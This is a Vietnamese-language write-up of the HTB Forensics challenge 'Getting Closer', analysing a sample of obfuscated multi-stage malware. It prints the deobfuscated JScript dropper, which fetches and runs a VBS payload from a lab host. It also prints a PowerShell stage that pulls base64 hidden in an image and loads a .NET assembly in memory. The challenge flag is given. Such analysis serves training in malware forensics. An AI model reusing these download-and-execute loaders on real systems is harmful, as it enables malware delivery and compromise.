---
title: "Getting Closer"
description: "Tasked with defending the antidote's research, a diverse group of students united against a relentless cyber onslaught. As codes clashed and defenses were..."
pubDate: 2026-04-05
lang: vi
category: writeup
ctf: "HTB Forensics"
difficulty: "Easy"
tags:
  - "Writeup"
  - "Forensics"
  - "HTB"
  - "Easy"
cover: "/images/covers/htb.jpg"
---

## 1. Scenario
* **Given:** một file JavaScript tên `vaccine.js`
* **Description:** Được giao nhiệm vụ bảo vệ nghiên cứu về thuốc giải độc, một nhóm sinh viên đã hợp sức chống lại làn sóng tấn công mạng không ngừng nghỉ. Một cuộc tấn công lén lút có thể đã xuyên thủng hàng phòng thủ của họ. Hãy cùng các sinh viên Đại học Hackster phân tích file được cung cấp để phát hiện cuộc tấn công này trong tương lai. Note: Đảm bảo chỉnh `/etc/hosts` để mọi hostname tìm được trỏ về Docker IP.
* **Hints:**   
    * Không có gợi ý

## 2. Investigation
### CLOSER AND CLOSER
Mở file JavaScript trong `VSCode` xem nó làm gì:

![](/images/posts/getting-closer/2026-03-27_00-59.png)

Như ta thấy, script bị obfuscate khá mạnh. Tuy nhiên attacker chỉ obfuscate tên biến và tên hàm chứ không giấu lệnh thật, nên ta chỉ cần copy file rồi đổi lại tên biến:

```js
var a = new ActiveXObject("MSXML2.XMLHTTP.6.0");
var b = new ActiveXObject("Scripting.FileSystemObject");
var c = new ActiveXObject("WScript.Shell");
var d = 'C:\\Windows\\Temp';
var e = b.GetTempName() + ".vbs"; 
var f = b.BuildPath(d, e);
a.open("GET", "http://infected.human.htb/d/BKtQR", false);
a.send();

if (a.status === 200) {
    var scriptText = a.responseText;
    var h = b.CreateTextFile(f, true);
    h.write(scriptText);
    h.close();
    var i = c.Exec('wscript "' + f + '"');
    while (i.Status === 0) {
        WScript.Sleep(100);
    }
    b.DeleteFile(f);

} else {
    WScript.Echo("Fatal: " + a.status);
}

// I skipped the 2 function since they were not called anywhere.
```

Ta dễ dàng thấy script gửi một **GET** request để tải payload từ URL `http://infected.human.htb/d/BKtQR`, sau đó lưu payload độc hại vào `C:\\Windows\\Temp` dưới dạng file `.vbs`. Nếu server trả về `200 - OK`, malware lập tức tạo file, thực thi rồi tự xóa mình đi.

Giờ ta có thể tải payload độc hại từ URL đó bằng `curl`:

![](/images/posts/getting-closer/2026-03-30_14-28.png)

Mở malware ra thì thấy thêm một VBS script bị obfuscate khá nặng nữa:

![](/images/posts/getting-closer/2026-04-05_12-26.png)

Nhưng một lần nữa, script chỉ đổi tên biến, nên mình thay lại vài tên cho dễ đọc. Mình khuyên nên đổi `tomqOXAFzrtBfQNTWGTuDgkLdYgzpoJtKGfuDsVESyJFHtcTuIutPkyuVQpwGLbFvLzIXmwguYvYDQgGkwihbveHvvcwfRqtjiREeQFyWwImwPIYWQUCUkxpKztLmHwNlIJgvNGzLQmRPuWNmhjWkXYLnDNfNpXwZwmVMhIMMViCmFVUKhHgGZowKY` và `ceihQqALcGOIRltJWcbOAcczSqDgPWBanKbSRhvIyWcOXwSUZYlOlkclnTvWYtPYJsIsCAOyBOKcIDbKqydbbQiROKGvDcbByIJqSQCGrePhAfCReMhvmGlwtLvcWqUCiAyqsZyYOpOIXbGruLZvpKmQRrqRlZiOocSlSZyyURrGTlriyLKUecKSRGfbDLCeQxKqwTaD`; ở đây mình đổi chúng thành `a` và `h`:

![](/images/posts/getting-closer/2026-04-05_12-41.png)

Đầu tiên attacker gán cho biến `h` một chuỗi dài theo pattern `em9tYmllc`, thay ba chuỗi con cụ thể bằng chữ `P`, rồi gán `h` vào `a` thông qua biến `$Codigo`; từ đây ta nhận ra `a` chính là PowerShell script cuối cùng cần tìm.

Tiếp theo là đoạn đảo chuỗi này:

![](/images/posts/getting-closer/2026-04-05_12-44.png)

Giải mã ra ta có:

```ps1
;$OWjuxd = [sytem.Text.encoding]::UnicodeGetString.
```

Tiếp đó script nối thêm vài chuỗi vào biến `a`, rồi thay thế các chuỗi đó bằng từng chữ cái:

```vb
a = Replace(a, "TQIJoIsDKygFhOhIUsFhmYGpMtHYXYriuBkzrHlGxHgtwOVBcJpaoSYXwYihoBDwDRSCDEGplfmoDjPrgYmdejlOxRRTwXXqUxtEpkdbzFGZtRYqCBgefVWmDfUZnbLpaQQTIAMcveTJekTjNZjNfCJawQsxvvTLaqAKZUciNlCQgVQFoKfnXYUTpOaNcbqsaDpdjNnD", "e")
a = Replace(a, "YdiovnqyjTDXTaRYzrOrPtPSPEkGydtHpsDzuMmtvwWDgfonHmlbiWofBzfzWwPCyghETBLJtSXhZTteJymwidWxlLmZRoJmxzHcFtMNHFLqYxcpgFpHeIhwiWILHovZEyZuwgHbTGwMVrwwjpWojiuZPXGPnkWzSsIhWOckYJSLGuGYaBQbdomrjcmnDFZVNWqVGjwx", "o")
a = Replace(a, "ZjJMuHOyfLrFRZQLRAMejVORkrLmnSCXRqVNBLINqTtavYGXNKmWkKgLUKpRuknZoStcKiPTtlSLTzbLLKnqBLvCxwwfYDUEJVRbZAqnPXJFfwKgaKoaTyXvWlktaXauDNHvgmoqbgdjOoBAwieAxhmIQTQGWVjowvkJpSMpEPnfitrQGRfXaVLxUPAmLRGwRAEgjqTg", "s")
a = Replace(a, "SjnKkClLMbtbUbEphNmdQTEXfhFHyXgQvKXvohDxuaGQdsTVSnrqEPEsLAdRQxDbDqFawzwRYThIFGZFjDIAEWMnWgxyLATxLKfXLJGtQgEqlXlrEBLbufduqlrgvcKaQAuxxmISiInqdFxetxSvuwcnvTQZlRnsnrezMZamRBgFTQGJcmEpKQISyYXRLVbdBQEdwdle", "t")
a = Replace(a, "VXIxBYQSKDryEAULIfGtTdegkaavJdWnPtXZlxmbyRZbRztkgJXWSKYsPfdAvLjUlqQqikfohaKubLssSrhTyIatsqjlfjIBXVfmwFkVqYIyCtYmjprSExKIzpcAdoVBTPRwuxasqmXvYvnHQlXgZBCYBqolLMBaNbIspDogrWvPdQlBBtHAGkUozkbMEJZIHTuiLIxX", "a")
a = Replace(a, "adAuCBFCwdFvnAC", "A")
```

Sau khi có payload cuối, nó gọi `ESyJFHtcTuIutPkyuVQpwGLbFvLzIXmwguYvYDQgGkwihbveHvvcwfRqtjiREeQFyWwImwPIYWQUCUkxpKztLmHwNlIJgvNGzLQmRP` (đã được gán bằng `WScript.CreateObject("WScript.Shell")` ở dòng 20) để chạy malware.

Giờ đã hiểu luồng hoạt động của script, ta dễ dàng lấy được payload bằng cách sửa lại script gốc:

```vb
' Delete the last line where the script try to run the malware
' Add this lines to the bottom of the script to save the output to a text file
Set k = CreateObject("Scripting.FileSystemObject")
Set output = k.CreateTextFile("<your_path>\Getting Closer\decrypted_code.txt", True)
output.WriteLine(tomqOXAFzrtBfQNTWGTuDgkLdYgzpoJtKGfuDsVESyJFHtcTuIutPkyuVQpwGLbFvLzIXmwguYvYDQgGkwihbveHvvcwfRqtjiREeQFyWwImwPIYWQUCUkxpKztLmHwNlIJgvNGzLQmRPuWNmhjWkXYLnDNfNpXwZwmVMhIMMViCmFVUKhHgGZowKY)
```

Sau khi lấy được file text, ta copy vào CyberChef:

![](/images/posts/getting-closer/2026-04-05_13-03.png)

Ở dòng cuối cùng lại có thêm một lệnh replace trước khi chuyển payload base64 về lệnh thật. Áp dụng recipe `Find/Replace`, `From Base64` và `Remove null bytes` sau khi bỏ phần thừa, ta dễ dàng giải mã `$OWjuxd`:

![](/images/posts/getting-closer/2026-03-30_14-27.png)

```ps1
$imageUrl  =  'http://infected.zombie.htb/WJveX71agmOQ6Gw_1698762642.jpg';
$webClient  =  New - Object System.Net.WebClient;
$imageBytes  =  $webClient.DownloadData($imageUrl);
$imageText  =  [System.Text.Encoding]::UTF8.GetString($imageBytes);
$startFlag  =  '<<BASE64_START>>';
$endFlag  =  '<<BASE64_END>>';
$startIndex  =  $imageText.IndexOf($startFlag);
$endIndex  =  $imageText.IndexOf($endFlag);
$startIndex  - ge 0  - and $endIndex  - gt $startIndex;
$startIndex  +  =  $startFlag.Length;
$base64Length  =  $endIndex  -  $startIndex;
$base64Command  =  $imageText.Substring($startIndex,  $base64Length);
$commandBytes  =  [System.Convert]::FromBase64String($base64Command);
$loadedAssembly  =  [System.Reflection.Assembly]::Load($commandBytes);
$type  =  $loadedAssembly.GetType('Fiber.Home');
$method  =  $type.GetMethod('VAI').Invoke($null,  [object[]] ('ZDVkZmYyMWIxN2VlLTFmNDgtNWM3NC1jOTM0LWQ3M2MyYTYzPW5la290JmFpZGVtPXRsYT90eHQucmVmc25hcnQvby9tb2MudG9wc3BwYS5mOTNjNi1nbmlrY2FoL2IvMHYvbW9jLnNpcGFlbGdvb2cuZWdhcm90c2VzYWJlcmlmLy86c3B0dGg=' ,  'dfdfd' ,  'dfdf' ,  'dfdf' ,  'dadsa' ,  'de' ,  'cu'))
```

Thêm một script nữa, lần này nó tải một ảnh từ `http://infected.zombie.htb/WJveX71agmOQ6Gw_1698762642.jpg`. Tuy nhiên attacker dùng `imageBytes` để tách payload ẩn trong ảnh. Trong ảnh có hai chuỗi đánh dấu `<<BASE64_START>>` và `<<BASE64_END>>`, attacker sẽ lấy toàn bộ byte mã hóa giữa hai mốc này, giải mã rồi nạp thẳng vào RAM để thực thi.

Giờ ta `curl` ảnh về để phân tích tiếp:

![](/images/posts/getting-closer/2026-03-30_14-26.png)

Mình dùng `strings` và `grep` để trích xuất dữ liệu ẩn, sau đó đưa lên CyberChef giải mã là ra flag:

![](/images/posts/getting-closer/2026-03-30_14-23.png)

* **Note:** Lúc viết writeup này mình vẫn không nhớ sao lúc đó lại dùng tới 2 recipe reverse, maybe I was tripping lol, but we get the flag anyway.

## 3. Solution
1. **Kết quả:** Flag là `HTB{0n3_St3p_cl0s3r_t0_th3_cur3}`


